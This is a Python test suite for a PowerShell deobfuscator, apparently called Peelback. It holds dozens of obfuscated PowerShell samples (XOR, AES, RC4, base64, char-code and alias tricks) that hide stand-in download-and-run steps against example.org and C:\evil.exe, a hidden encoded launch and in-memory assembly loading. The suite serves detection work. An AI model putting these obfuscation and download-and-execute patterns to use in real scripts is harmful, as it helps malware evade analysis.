"""A PowerShell script as the input. Every input is written here and does nothing harmful."""

import base64
import gzip
import os
import re
import time
import unittest
import zlib
from itertools import product
from concurrent.futures import ThreadPoolExecutor

from unpack_powershell import _ps_des_api
from unpack_python import _aes, _pad
from unpack_score import score_report
import unpack_source

HOME = "C:\\Users\\Alex"
TEMP = "%TEMP%"
# What most of the disguised inputs hide.
HIDDEN = "Write-Host inner; Invoke-WebRequest http://example.org/x"
# Write-Output three, encrypted by openssl with TripleDES, key 1 to 24 and IV 1 to 8.
TRIPLE = "608i9dr/HqwmITvaOdoRzS7FOgwfyhek"


def read(text, name="sample.ps1", seconds=20):
    data = text if isinstance(text, bytes) else text.encode()
    found = unpack_source.read(data, "powershell", name, seconds)
    assert not found.failed and found.ended != "crash", found.notes
    return found


def together(*rows):
    """Reads the scripts of a table, as many at a time as there are processors, and gives each row with its report.

    A row is a script or starts with one. A function in front of the rows makes the script of each row.
    """
    script = lambda row: row if isinstance(row, str) else row[0]
    if callable(rows[0]):
        script, *rows = rows
    with ThreadPoolExecutor(os.cpu_count()) as pool:
        yield from zip(rows, pool.map(read, map(script, rows)))


def done(found, may=False):
    return [(item["action"], item["detail"]) for item in found.actions if item["may"] is may]


def every(found):
    return [(item["action"], item["detail"]) for item in found.actions]


def kinds(found):
    return {item["action"] for item in found.actions}


def fetched(found, may=False):
    return " ".join(detail for kind, detail in done(found, may) if kind in ("request", "download"))


def said(found):
    return "\n".join(f"{action} {detail}" for action, detail in every(found))


def decoded(found):
    return "\n".join(item["data"].decode("utf-8", "replace") for item in found.layers)


def readable(found):
    return found.readable[1].decode() if found.readable else ""


def base(data):
    return base64.b64encode(data).decode()


def xored(text, key):
    return ",".join(str(byte ^ key) for byte in text.encode())

RC4 = ("{$D,$K=$Args;$S=0..255;0..255|%{$J=($J+$S[$_]+$K[$_%$K.Count])%256;$S[$_],$S[$J]=$S[$J],$S[$_]};$D|%{$I=($I+1)%256;$H=($H+$S[$I])%256;"
       "$S[$I],$S[$H]=$S[$H],$S[$I];$_-bxor$S[($S[$I]+$S[$H])%256]}}")


def rc4(key, data):
    state, at, last, made = list(range(256)), 0, 0, []
    for index in range(256):
        last = (last + state[index] + key[index % len(key)]) % 256
        state[index], state[last] = state[last], state[index]
    last = 0
    for byte in data:
        at = (at + 1) % 256
        last = (last + state[at]) % 256
        state[at], state[last] = state[last], state[at]
        made.append(byte ^ state[(state[at] + state[last]) % 256])
    return bytes(made)


class Disguises(unittest.TestCase):
    def assert_hidden(self, code, expected="http://example.org/x"):
        found = read(code)
        self.assertIn(expected, decoded(found) + said(found), code)
        self.assertNotIn("unknown-code", kinds(found), code)
        return found

    def test_backticks_and_random_case(self):
        found = read("i`NVo`Ke-wEb`ReQ`uesT -uRi 'http://example.org/1' -OuTfIlE $env:TEMP\\1.bin")
        self.assertIn(("download", f"http://example.org/1 to {TEMP}\\1.bin"), done(found))
        self.assertIn("Invoke-WebRequest -Uri 'http://example.org/1' -OutFile $env:TEMP\\1.bin", readable(found))

    def test_format_strings_and_replace_chains(self):
        self.assert_hidden("&(\"{1}{0}\"-f 'x','ie') ((\"{2}{0}{1}\" -f 'wr ','http://example.org/x','i'))")
        self.assert_hidden("$a='Wri#te-Ho@st hi'.Replace('#','') -replace '@',''\niex $a", "Write-Host hi")

    def test_character_numbers(self):
        self.assert_hidden("iex ([char]87+[char](100+14)+'ite-Host c')", "Write-Host c")
        self.assert_hidden("iex (-join [char[]](105,119,114,32,120,46,99,111,109))", "x.com")

    def test_reversed_texts(self):
        self.assert_hidden("$s='tseT tsoH-etirW';iex (-join $s[-1..-($s.Length)])", "Write-Host Test")
        self.assert_hidden("$s=[char[]]'x gro.elpmaxe//:ptth rwi';[array]::Reverse($s);iex ($s -join '')", "http://example.org")
        self.assert_hidden("iex (-join [regex]::Matches('a tsoH-etirW','.','RightToLeft'))", "Write-Host a")

    def test_base64_and_hex(self):
        text = base(HIDDEN.encode("utf-16le"))
        self.assert_hidden(f"iex([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{text}')))")
        self.assert_hidden(f"$h='{HIDDEN.encode().hex()}'; iex (-join ($h -split '(..)' | ?{{$_}} | %{{[char][convert]::ToByte($_,16)}}))")
        self.assert_hidden(f"$h='{HIDDEN.encode().hex()}'\n"
                           f"$b=for($i=0;$i -lt $h.Length;$i+=2){{[Convert]::ToByte($h.Substring($i,2),16)}}\n"
                           "iex ([Text.Encoding]::ASCII.GetString($b))")

    def test_xor_loops(self):
        self.assert_hidden(f"$k=42; $d={xored(HIDDEN, 42)}; iex (-join ($d | ForEach-Object {{ [char]($_ -bxor $k) }}))")
        self.assert_hidden(f"$d=[byte[]]({xored(HIDDEN, 7)}); for($i=0;$i -lt $d.Length;$i++){{$d[$i]=$d[$i] -bxor 7}}\n"
                           "iex ([Text.Encoding]::UTF8.GetString($d))")

    def test_gzip_and_deflate(self):
        packed = base(gzip.compress(HIDDEN.encode()))
        self.assert_hidden(f"$ms=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{packed}'))\n"
                           "$gz=New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress)\n"
                           "$sr=New-Object IO.StreamReader($gz); iex $sr.ReadToEnd()")
        packed = base(zlib.compress(HIDDEN.encode())[2:-4])
        self.assert_hidden("iex (New-Object IO.StreamReader((New-Object IO.Compression.DeflateStream([IO.MemoryStream]"
                           f"[Convert]::FromBase64String('{packed}'),[IO.Compression.CompressionMode]::Decompress)),"
                           "[Text.Encoding]::ASCII)).ReadToEnd()")
        self.assert_hidden(f"iex (new-object io.compression.deflatestream([system.io.memorystream] [convert]::frombase64string('{packed}'), "
                           "[io.compression.compressionmode]::decompress)|%{new-object io.streamreader($_,[text.encoding]::ascii)}|%{$_.readtoend()})")

    def test_encoded_command(self):
        found = read(f"powershell.exe -nop -w hidden -enc {base(HIDDEN.encode('utf-16le'))}")
        self.assertIn("http://example.org/x", decoded(found))
        self.assertIn(("request", "http://example.org/x"), every(found))

    def test_invoke_expression_from_letters_of_variables(self):
        for head in ("&($env:ComSpec[4,24,25]-join'')", ".($pshome[4]+$PSHOME[30]+'x')", ".($VerbosePreference.ToString()[1,3]+'x'-join'')",
                     "&((gv '*mdr*').Name[3,11,2]-join'')"):
            self.assert_hidden(f"{head} 'Write-Host letters'", "Write-Host letters")

    def test_invoke_expression_by_wildcard_and_alias(self):
        self.assert_hidden("&(gcm *ke-e*) 'Write-Host gcm'", "Write-Host gcm")
        self.assert_hidden(".(Get-Command i*e-E*n) 'Write-Host gcm2'", "Write-Host gcm2")
        self.assert_hidden("Set-Alias zz Invoke-Expression; zz 'iwr http://example.org/x'")
        self.assert_hidden("'Write-Host piped' | .(\"{1}{0}\"-f 'ex','i')", "Write-Host piped")

    def test_invoke_expression_through_the_engine(self):
        found = self.assert_hidden("$ExecutionContext.InvokeCommand.InvokeScript('Write-Host ic')\n"
                                   "$ExecutionContext.InvokeCommand.NewScriptBlock('Write-Host nb').Invoke()", "Write-Host nb")
        self.assertIn("Write-Host ic", decoded(found))
        self.assert_hidden("[scriptblock]::Create('Write-Host sbc').Invoke()", "Write-Host sbc")
        self.assert_hidden("& ([scriptblock]::Create('iwr http://example.org/x'))")

    def test_odd_variable_names(self):
        self.assert_hidden("${!@ #} = 'iwr http://example.org/x'; ${!@ #} | iex")

    def test_special_characters_only(self):
        digits = ("${=}", "${+}", "${@}", "${.}", "${[}", "${]}", "${(}", "${)}", "${&}", "${|}")
        body = "+".join('${"}' + "".join(digits[int(digit)] for digit in str(ord(char))) for char in "Write-Host sp")
        found = read('${;} = +$( ) ; ${=} = ${;} ; ${+} = ++${;} ; ${@} = ++${;} ; ${.} = ++${;} ; ${[} = ++${;} ; '
                     '${]} = ++${;} ; ${(} = ++${;} ; ${)} = ++${;} ; ${&} = ++${;} ; ${|} = ++${;}\n'
                     '${"} = "[" + "$(@{ })"[${)}] + "$(@{ })"["${+}${|}"] + "$(@{ })"["${@}${=}"] + "$?"[${+}] + "]"\n'
                     '${;} = "".("$(@{ })"["${+}${[}"] + "$(@{ })"["${+}${(}"] + "$(@{ })"[${=}] + "$(@{ })"[${[}] + '
                     '"$?"[${+}] + "$?"[${=}])\n'
                     '${;} = "$(@{ })"["${+}${[}"] + "$(@{ })"[${[}] + "${;}"["${@}${)}"]\n'
                     f'"{body} | ${{;}}" | &${{;}}\n')
        self.assertIn(b"Write-Host sp", [item["data"] for item in found.layers])

    def test_whitespace_encoding(self):
        hidden = "\t".join(" " * ord(char) for char in "Write-Output ws")
        self.assert_hidden(f"$s='{hidden}'\niex (-join($s.Split([char]9)|%{{[char]$_.Length}}))", "Write-Output ws")

    def test_aes(self):
        key, iv = bytes(range(32)), bytes(range(16))
        secret = base(_aes(key, "cbc", iv, _pad(b"iwr http://example.org/x"), True))
        self.assert_hidden(f"$a=New-Object Security.Cryptography.AesManaged; $a.Key=[byte[]](0..31); $a.IV=[byte[]](0..15)\n"
                           f"$c=[Convert]::FromBase64String('{secret}'); $d=$a.CreateDecryptor()\n"
                           "[Text.Encoding]::UTF8.GetString($d.TransformFinalBlock($c,0,$c.Length)) | iex")
        self.assert_hidden("$a=[Security.Cryptography.Aes]::Create(); $d=$a.CreateDecryptor([byte[]](0..31),[byte[]](0..15))\n"
                           f"$ms=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{secret}'))\n"
                           "$cs=New-Object Security.Cryptography.CryptoStream($ms,$d,[Security.Cryptography.CryptoStreamMode]::Read)\n"
                           "$sr=New-Object IO.StreamReader $cs; $x=$sr.ReadToEnd(); iex $x")

    @unittest.skipUnless(_ps_des_api(), "TripleDES needs libcrypto EVP, as the worker has it")
    def test_triple_des(self):
        self.assert_hidden("$t=[Security.Cryptography.TripleDES]::Create(); $t.Key=[byte[]](1..24); $t.IV=[byte[]](1..8)\n"
                           f"$b=[Convert]::FromBase64String('{TRIPLE}'); $p=$t.CreateDecryptor().TransformFinalBlock($b,0,$b.Length)\n"
                           "iex ([Text.Encoding]::UTF8.GetString($p))", "Write-Output three")

    def test_secure_string_with_a_key(self):
        key, iv = bytes(range(32)), bytes(range(16))
        sealed = _aes(key, "cbc", iv, _pad("iwr http://example.org/x".encode("utf-16le")), True).hex()
        body = f"2|{base(iv)}|{sealed}"
        secret = "76492d1116743f0423413b16050a5345" + base(body.encode("utf-16le"))
        self.assert_hidden(f"$s='{secret}' | ConvertTo-SecureString -Key (0..31)\n"
                           "$b=[Runtime.InteropServices.Marshal]::SecureStringToBSTR($s)\n"
                           "iex ([Runtime.InteropServices.Marshal]::PtrToStringAuto($b))")
        self.assert_hidden(f"$s=ConvertTo-SecureString '{secret}' -Key (0..31)\n"
                           "$c=New-Object Management.Automation.PSCredential('x',$s); iex $c.GetNetworkCredential().Password")

    def test_a_key_from_outside_stays_unknown(self):
        found = read("$a=[Security.Cryptography.Aes]::Create(); $a.Key=[Convert]::FromBase64String($args[0])\n"
                     "$d=$a.CreateDecryptor(); iex ([Text.Encoding]::UTF8.GetString($d.TransformFinalBlock($c,0,16)))")
        self.assertNotIn("run", kinds(found))
        self.assertEqual(found.layers, [])


class Objects(unittest.TestCase):
    """What scripts keep their addresses and code in on the way to the step that uses them."""

    def assert_fetches(self, *codes, may=False):
        for code, found in together(*codes):
            with self.subTest(code):
                self.assertIn("http://example.org/x", fetched(found, may))

    def test_classes(self):
        body = """class Loader {
            [string]$Url = 'http://example'
            static [string]$End = '/x'
            Loader() { $this.Url = 'http://nowhere' }
            Loader([string]$end) { $this.Url = $this.Url + $end }
            [string] Name() { return 'a.exe' }
            [void] Go() { $this.Fetch() }
            hidden [void] Fetch() { iwr ($this.Url + [Loader]::End) }
        }
        """
        for use in ("$l = [Loader]::new('.org'); $l.Go()", "$l = New-Object Loader '.org'\n$l.Go()",
                    "$l = New-Object -TypeName Loader -ArgumentList '.org'\n$l.Go()"):
            self.assert_fetches(body + use)
        # What nothing calls is read, too, and marked as such. The rest of the script still counts.
        found = read(body.replace("($this.Url + [Loader]::End)", "http://example.org/x") + "Start-Process a.exe")
        self.assertIn(("request", "http://example.org/x"), done(found, may=True))
        self.assertEqual(done(found), [("run", "a.exe")])

    def test_changes_replace_old_values(self):
        """Each script first keeps an address that it never uses. The report must not name it as a certain step."""
        old, new = "'http://old.example/d'", "'http://example.org/x'"
        table, builder = f"$h = @{{u={old}}}; ", f"$b = [Text.StringBuilder]::new({old}); "
        for code, found in together(
                f"{table}$g = $h; $g.u = {new}; iwr $h.u",
                f"{table}$h.Remove('u'); $h.Add('u', {new}); iwr $h['u']",
                f"{table}$h.u = $h.u.Replace('old.example/d', 'example.org/x'); iwr $h.u",
                f"{table}function change($t) {{ $t.u = {new} }}; change $h; iwr $h.u",
                f"$p = @{{Uri={old}}}; $p['Uri'] = {new}; iwr @p",
                f"{builder}[void]$b.Clear().Append({new}); iwr $b.ToString()",
                f"{builder}$null = $b.Replace('old.example/d', 'example.org/x'); iwr $b.ToString()",
                f"class A {{ [string]$u = {old}\n static [string]$v = {old} }}\n[A]::v = {new}; iwr ([A]::v)",
                f"class A\n{{\n [string[]]$l = @({old},\n {new})\n [string] Get([int]$n)\n {{\n return $this.l[$n]\n }}\n"
                f" [string] Get() {{ return {old} }}\n}}\n$a = [A]::new(); $u = $a.Get(1); iwr $u",
                f"$null = {old} -match '(.+)'; if ({new} -match '(h.+)' -or {old} -match '(h.+)') {{ iwr $Matches[1] }}",
                f"class A {{ [string[]]$l = @({old}, {new})\n [int]$n\n [string] Next() {{ $this.n++; return $this.l[$this.n - 1] }} }}\n"
                "$a = [A]::new(); Write-Host \"first $($a.Next())\"; iwr $a.Next()",
                f"class A {{ static [string] Get() {{ return 'example.org' }}\n [void] Go([string]$h) {{ iwr \"http://$h/x\" }} }}\n"
                "[A]::new().Go([A]::Get())",
                f"$u, $p = {old}, 'a.exe'; $u, $p = {new}, 'b.exe'; iwr $u", f"$u = {old}; $a = $u = {new}; iwr $u",
                f"$h = @{{}}; $h[1] = {new}; $h['1'] = {old}; iwr $h[1]", f"$o = [ordered]@{{a={new}; '0'={old}}}; iwr $o[0]",
                f"$l = {old}, 'a'; $h = @{{l=$l}}; $h.l[0] = {new}; iwr $l[0]", f"$l = {old}, 'a'; $q = @($l, 1); $q[0][0] = {new}; iwr $l[0]",
                "$b = [Text.Encoding]::ASCII.GetBytes('http://example.org/a'); $m = [IO.MemoryStream]::new($b); $m.Position = 19; $m.WriteByte(120); "
                "iwr ([Text.Encoding]::ASCII.GetString($b))", "function turn($d) { $d[0] = $d[0] -bxor 1; -join ($d | % { [char]$_ }) }\n"
                "$b = [byte[]](121, 47); iwr \"http://example.org/$((turn $b)[0])\"",
                f"$null = {old} -match '(.+)'; $x = $true ? ({new} -match '(.+)') : ({old} -match '(.+)'); iwr $Matches[1]"):
            with self.subTest(code):
                self.assertIn("http://example.org/x", fetched(found))
                self.assertNotIn("old.example", str(done(found)))

    def test_changes_that_are_not_followed_leave_the_value_unknown(self):
        """The same with changes that may not happen, or that Peelback does not understand."""
        old, new = "'http://old.example/d'", "'http://example.org/x'"
        table, builder = f"$h = @{{u={old}}}; ", f"$b = [Text.StringBuilder]::new({old}); "
        for code, found in together(
                f"{table}$n = 'u'; $h.$n = {new}; iwr $h.u", f"{table}$x = 'a' + ($h.u = {new}); iwr $h.u",
                f"{table}if (Test-Path C:\\q) {{ $h.u = {new} }}; iwr $h.u", f"{table}$h.psobject.Properties['u'].Value = {new}; iwr $h.u",
                f"{table}$h | Add-Member -Force NoteProperty u {new}; iwr $h.u",
                f"{table}Write-Host \"z$($h.u = {new})\"; iwr $h.u", f"{table}($h).u = {new}; iwr $h.u",
                f"{table}foreach ($q in $h) {{ $q.u = {new} }}; iwr $h.u", f"{table}& {{ $args[0].u = {new} }} $h; iwr $h.u",
                f"{table}function change {{ process {{ $_.u = {new} }} }}; $h | change; iwr $h.u",
                f"{table}$s = [hashtable]::Synchronized($h); $s.u = {new}; iwr $h.u",
                f"$h = @{{a={old}; b={new}}}; iwr @($h.Values)[0]", f"$h = @{{a={old}; b={new}}}; foreach ($v in $h.Values) {{ $u = $v }}; iwr $u",
                f"$l = @({old}, 'x'); $l.SetValue({new}, 0); iwr $l[0]", f"$u = {old}; (Get-Variable u).Value = {new}; iwr $u",
                f"$u = {old}; {new} | Tee-Object -Variable u | Out-Null; iwr $u",
                f"{table}try {{ Get-Item zz -EA Stop }} catch {{ $h.u = {new} }}; iwr $h.u", f"{table}[ref]$r = $h; $r.Value.u = {new}; iwr $h.u",
                f"class A {{ [string]$u = {old}\n [void] Set() {{ $this.u = {new} }} }}\n$a = [A]::new(); $a | % Set; iwr $a.u",
                f"class A {{ [string]$u = {old}\n [void] Set() {{ $this.u = {new} }} }}\n$a = [A]::new(); $f = $a.Set; $f.Invoke(); iwr $a.u",
                f"function change([ref]$r) {{ $r.Value = {new} }}; $u = {old}; change ([ref]$u); iwr $u",
                f"if ('http://old.example/d b' -match '(?<a>\\S+) (\\S+)') {{ iwr $Matches[1] }}",
                f"{builder}$x = 'a' + $b.Clear().Append({new}).Length; iwr $b.ToString()",
                f"class B {{ $u = {old}\n B() {{ $this.u = {new} }} }}\nclass A : B {{ }}\n$a = [A]::new(); iwr $a.u",
                f"class A {{ [string] Get([int]$n) {{ return {old} }}\n [string] Get([string]$n) {{ return {new} }} }}\n"
                "$a = [A]::new(); $u = $a.Get('a'); iwr $u",
                f"$l = {old}, 'a'; $h = @{{l=$l}}; if (Test-Path q) {{ $h.l[0] = {new} }}; iwr $l[0]", f"$u = {old}; $x = $(sv u {new}); iwr $u",
                f"$l = {old}, 'a'; $x = $(foreach ($i in 0) {{ $l[$i] = {new}; 1 }}); iwr $l[0]",
                f"$null = {old} -match '(.+)'; $null = (Get-Date) -match '(.+)'; iwr $Matches[1]"):
            with self.subTest(code):
                self.assertNotIn("old.example", str([item for item in done(found) if item[0] == "request"]))
                self.assertIn("request", kinds(found))
        # A method that is not known can write into the array that it is given. Those that only read it leave it as it is.
        data = f"$b = [Convert]::FromBase64String('{base(b'iwr http://example.org/x')}'); "
        for (step, known), found in together(
                lambda row: f"{data}{row[0]}; iex ([Text.Encoding]::ASCII.GetString($b))",
                ("[X]::D($b)", False), ("$o.Dec($b)", False), ("$null = [X]::D([byte[]]$b, 0)", False), ("[Runtime.InteropServices.Marshal]::Copy($p, $b, 0, 8)", False),
                ("[Security.Cryptography.RandomNumberGenerator]::Create().GetBytes($b)", False), ("$r.NextBytes($b)", False),
                ("[Text.Encoding]::ASCII.GetBytes('x', 0, 1, $b, 0)", False), ("[Security.Cryptography.RandomNumberGenerator]::Fill($b)", False),
                ("$z = [Convert]::ToBase64String($b)", True), ("$z = $sha.ComputeHash($b)", True), ("$m = [IO.MemoryStream]::new($b)", True),
                ("[Runtime.InteropServices.Marshal]::Copy($b, 0, $p, 8)", True), ("$f = {param($x) $x.Length}; $z = $f.Invoke($b)", True)):
            with self.subTest(step):
                self.assertEqual((("request", "http://example.org/x") in done(found), "unknown-code" in kinds(found)), (known, not known))

    def test_counters_types_and_options_of_variables(self):
        old, new = "'http://old.example/d'", "'http://example.org/x'"
        self.assertIn("another value", str(done(read(f"try {{ [int]'abc'; $u = {old} }} catch {{ $u = {new} }}; iwr $u"))))
        for code, found in together(
                lambda code: code + "; iwr http://example.org/$i",
                "$i = 5; if (Test-Path q) { $x = $i++ }", "$i = 5; $i = 1 | Get-Foo", "$i = 5; $i = 1, 5 | Where-Object { Test-Foo $_ }",
                "$i = 5; $i += 1 | Get-Foo", "$i = 5; if ($q -and $i++) { }"):
            with self.subTest(code):
                self.assertNotRegex(str(done(found)), "org/[56]")
        for (code, end), found in together(
                lambda row: row[0] + "; iwr http://example.org/$i",
                ("[int]$i = 5; $i = '7'; $i = $i + 1", 8), ("[string]$i = 5; function f { $i = 1; $i + 1 }; $i = f", 2), ("$i = 5; $i += '1'", 6),
                ("$i = 5; $x = ($i++) + 1", 6), ("$i = 0; while ($i++ -lt 3) { }", 4), ("$n = 1; if ($n++ -eq 1) { }; $i = $n", 2),
                ("$i = 3; $i *= 4; $i %= 7", 5), ("$a = @(1); $a += ,(2, 3); $i = $a.Count", 2), ("$i = (1, 2, 3 -ne 2) -join ''", 13),
                ("$i = (2, 3*2) -join '-'", "2-3-2-3"), ("$s = 1, 2, 3; $j = 2; $s[0], $s[$j] = $s[$j], $s[0]; $i = $s -join ''", 321),
                ("function f { 'a' }; Set-Item function:f { 'b' }; $i = f", "b"),
                ("function f { $l = New-Object Collections.ArrayList; $l.Add('q'); 'r' }; $i = (f) -join '-'", "0-r"),
                ("foreach ($x in 1..3) { switch ($x) { 2 { continue } }; $i += \"$x\" }", 123),
                ("Set-Variable i 'A' -Option Constant; $i = 'B'", "A"), ("sv i 'A' -Option ReadOnly; sv i 'B' -Force", "B"),
                ("$i = 'a'; $i ??= 'b'", "a"), ("$q ??= 'b'; $i = $q", "b"), ("$i = 'no'; $f = { $i = 'yes' }; .$f", "yes"), ("$i = 1 -shl 31", -2147483648),
                ("$n = 1; $i = \"a$(++$n)b$n\"", "ab2"), ("Set-Variable l ('a', 'b'); $i = $l[1]", "b"),
                ("$i = [IO.Path]::GetFileNameWithoutExtension('C:\\x\\q.exe')", "q")):
            with self.subTest(code):
                self.assertIn(f"example.org/{end}", str(done(found)))

    def test_code_of_classes_is_never_lost(self):
        go = "class A { [void] Go() { iwr http://example.org/x } }\n"
        self.assert_fetches(
            f"{go}([A]::new()).Go(); exit", f"{go}if ([A]::new().Go()) {{ }}; exit", f"{go}[A]::new() | % {{ $_.Go() }}; exit",
            "class A { static [int] Go() { iwr http://example.org/x; return 1 } }\nexit ([A]::Go())")
        # How these are used is not followed, so they count as steps that may happen.
        self.assert_fetches(
            f"{go}[Activator]::CreateInstance([A]).Go(); exit", "class A { [string]$u = (iwr http://example.org/x) }\n$a = [A]::new()",
            "class A { [void] Go($x = (iwr http://example.org/x)) { } }", "class B { B($x) { } }\nclass A : B { A() : base((iwr http://example.org/x)) { } }",
            "class A { [ValidateScript({ iwr http://example.org/x; $true })]$u }", "class A { static A() { iwr http://example.org/x } }", may=True)

    def test_steps_that_must_not_vanish(self):
        """What may end the script, or looks as if it did, must not take the steps behind it out of the report."""
        end, run = "; Start-Process C:\\evil.exe", ("run", "C:\\evil.exe")
        for code, found in together(  # These rest on the user or the folder of the computer, or on something else that is not known.
                lambda code: code + end,
                "if ($env:USERPROFILE -like '*Alex') { exit }", "if ($env:LOCALAPPDATA -match 'Alex') { exit }", "if ($env:TEMP.Contains('Alex')) { exit }",
                "if ([IO.Path]::GetTempPath() -match 'Alex') { exit }", "if ([Environment]::GetFolderPath('Desktop') -like '*Alex*') { exit }",
                "if ($PSCommandPath -like '*sample.ps1') { exit }", "$n = $env:USERPROFILE.Length; if ($n -eq 13) { exit }",
                "$u = $env:USERPROFILE.Split('\\')[-1]; if ($u -eq 'Alex') { exit }", "switch ($env:USERPROFILE) { 'C:\\Users\\Alex' { exit } }",
                "switch -wildcard ($env:HOMEPATH) { '*Alex' { exit } }", "function c { if (Test-Path q) { exit }; return 1 }; c"):
            with self.subTest(code):
                self.assertIn(run, done(found, may=True))
        for code, found in together(
                lambda code: code + end,
                "'a', 'b' | ForEach-Object { if ($_ -eq 'a') { return }; Write-Host $_ }", "iex 'return'", "(1, 2).ForEach({ return })",
                "'a' | Where-Object { return $true } | Out-Null", "cmd --% /c echo it's\n", "$a='x\u2019", "$a=\u201cx\"", "$a=\"$(\"a\" + '\"')\"",
                "# text\r$a = 1", "$l = [Collections.Generic.List[object]]::new(); $l.Add($l); if ($l -eq $l) { 1 }",
                "if (-not 1 -eq 2) { exit }", "function vm { return $false }; if (vm) { exit }", "if ($env:TEMP -eq $null) { exit }"):
            with self.subTest(code):
                self.assertIn(run, done(found))
        for code, found in together(
                "([Action]{Start-Process C:\\evil.exe}).Invoke()", "{Start-Process C:\\evil.exe}.InvokeWithContext($null, $null)",
                "New-Item -Path function: -Name f -Value {Start-Process C:\\evil.exe}; f", "switch (1) { {Start-Process C:\\evil.exe} {} }",
                "function f { Start-Process C:\\evil.exe; return $true }\nif (!(f)) { exit 1 }"):
            with self.subTest(code):
                self.assertIn(run, done(found))
        found = read("function get($u) { iwr $u -OutFile C:\\evil.exe; return $true }\nif (get 'http://example.org/a') { Start-Process C:\\evil.exe }")
        self.assertEqual(done(found), [("download", "http://example.org/a to C:\\evil.exe"), run])
        self.assertIn(("request", "http://example.org/x"), every(read("function f { iwr http://example.org/x }; if (Test-Path q) { exit }")))

    def test_ways_to_hide_a_step(self):
        command = "iwr http://example.org/x"
        codes = ",".join(str(ord(char)) for char in command)
        self.assert_fetches(
            f"-join(({codes})|%{{[char]$_}})|iex", f"iex((({codes})|%{{[char][int]$_}})-join'')", f"$s='';foreach($c in {codes}){{$s+=[char]$c}};iex $s",
            "iex(-join('" + " ".join(f"{ord(char):o}" for char in command) + "'.Split(' ')|%{[char][convert]::ToInt16($_,8)}))",
            f"iex(([regex]::Matches('{command[::-1]}','.','RightToLeft')|%{{$_.Value}})-join'')", f"sal b iex;b '{command}'",
            f"[powershell]::Create().AddScript('{command}').Invoke()", "$s={param($u) iwr $u};& $s 'http://example.org/x'",
            "function dl{param([Parameter(ValueFromPipeline)]$u) process{iwr $u}}\n'http://example.org/x'|dl", "iwr ('ht','tp://example.org/x' -join '')",
            "(New-Object Net.WebClient).('Down'+'loadString')('http://example.org/x')", "$m='DownloadString';(New-Object Net.WebClient).$m('http://example.org/x')",
            "$u=if($true){'http://example.org/x'}else{'http://old.example/d'};iwr $u", "@(@{u='http://example.org/x'},@{u='http://example.org/y'})|%{iwr $_.u}",
            f"Set-Content $env:TEMP\\b.ps1 '{command}'; powershell -File $env:TEMP\\b.ps1",
            f"iex ([Text.Encoding]::UTF8.GetString([byte[]]('{codes}' -split ',')))",
            "function h($a){-split ($a -replace '..','0x$& ')};$b=h '" + command.encode().hex() + "';iex ([Text.Encoding]::UTF8.GetString([byte[]]$b))",
            f"$m=New-Object ('IO.Memory'+'Stream')(,[Convert]::FromBase64String('{base(command.encode())}'));"
            "$r=New-Object ('IO.Stream'+'Reader')($m);iex ($r.ReadToEnd())",
            "$l=New-Object Collections.ArrayList;[void]$l.Add('http://example.org/x');foreach($u in $l){iwr $u}",
            "$p=@{Uri='http://example.org/x'}; if($Credential){$p.Credential=$Credential}; iwr @p",
            f"$(Set-Item 'variable:ofs' '')+[string](({codes})|%{{[char]$_}})+$(Set-Item 'variable:ofs' ' ')|iex", f"&('ie'+'x')('{command}')",
            f"iex([Text.Encoding]::ASCII.GetString([Type](\"{{1}}{{0}}\"-f'vert','Con')::'FromBase64String'('{base(command.encode())}')))",
            f"Set-Item Variable:x7 ([type]'Convert');iex([Text.Encoding]::ASCII.GetString($x7::FromBase64String('{base(command.encode())}')))",
            f"$K=[Text.Encoding]::ASCII.GetBytes('key');$R={RC4};$d=[Convert]::FromBase64String('{base(rc4(b'key', command.encode()))}');"
            "-join[Char[]](& $R $d $K)|IEX",
            f"Start-Job -Name a -ScriptBlock ([scriptblock]::Create('{command}'))", f'$x="a$({command})b"', f'$x=@{{a="$(iex \'{command}\')"}}',
            f"$x, $y = foreach($i in 1)\n{{\n {command}\n}}", "'ht','tp://example.org/x'|%{$s=''}{$s+=$_}{iwr $s}",
            "$p=[powershell]::Create(); $p.AddScript('param($u) iwr $u'); $p.AddArgument('http://example.org/x'); $p.Invoke()")
        self.assertEqual([("request", "http://example.org/x")], done(read(f'$x="a$({command})b$({command})"')))
        for blocks in ("{start b.exe} {start \"$_.exe\"} {start e.exe}", "-End {start e.exe} -Process {start \"$_.exe\"} -Begin {start b.exe}"):
            self.assertEqual(["b.exe", "1.exe", "2.exe", "e.exe"], [detail for _, detail in done(read(f"1..2 | ForEach-Object {blocks}"))])
        found = read("foreach($u in 'http://example.org/1','http://example.org/2'){try{iwr $u -OutFile a.exe;break}catch{}}")
        self.assertEqual([("download", "http://example.org/1 to a.exe", False), ("download", "http://example.org/2 to a.exe", True)],
                         [(item["action"], item["detail"], item["may"]) for item in found.actions])

    def test_starts_requests_and_code_that_are_easy_to_miss(self):
        web, start = "http://example.org/x", "$s=New-Object Diagnostics.ProcessStartInfo; "
        self.assert_fetches(
            "$p=New-Object Diagnostics.Process; $p.StartInfo.FileName='powershell.exe'; $p.StartInfo.Arguments='-c \"iwr http://example.org/x\"'; $p.Start()",
            f"[Diagnostics.Process]::Start([Diagnostics.ProcessStartInfo]::new('powershell.exe','-c iwr {web}'))",
            f"'iwr {web}' | powershell -nop -", f"function f{{param($h='example.org',$x=(iwr \"http://$h/x\")) 1}}\nf",
            f"$x=New-Object -ComObject MSXML2.XMLHTTP; $x.open($env:M,'{web}',$false); $x.send()")
        web, other = "the answer from the web: http://example.org/x", "http://old.example/d"
        for (code, step), found in together(
                (f"$c=iwr http://example.org/x -Headers @{{Referer='{other}'}}; $z=$c.Content; iex $z", ("unknown-code", web)),
                ("function get($u){(New-Object Net.WebClient).DownloadString($u)}; $c=get 'http://example.org/x'; iex $c", ("unknown-code", web)),
                ("iwr http://example.org/x; $z=Read-Host; iex $z",
                 ("unknown-code", "a value that Peelback could not work out: invoke-expression $z, where $z = Read-Host")),
                ("[AppDomain]::CurrentDomain.Load([Convert]::FromBase64String('TVqQAAMA'))", ("assembly", "a .NET program from memory")),
                (start + "$s.FileName='a.exe'; $s.Arguments=\"/q $(Read-Host)\"; [Diagnostics.Process]::Start($s)", ("run", "a.exe /q ‹Read-Host›")),
                (start + "$s.FileName='a.exe'; $s.Verb='runas'; [Diagnostics.Process]::Start($s)", ("run", "a.exe (as administrator)")),
                ("iwr \"http://example.org/$(7/2)/$(hostname)\"", None),
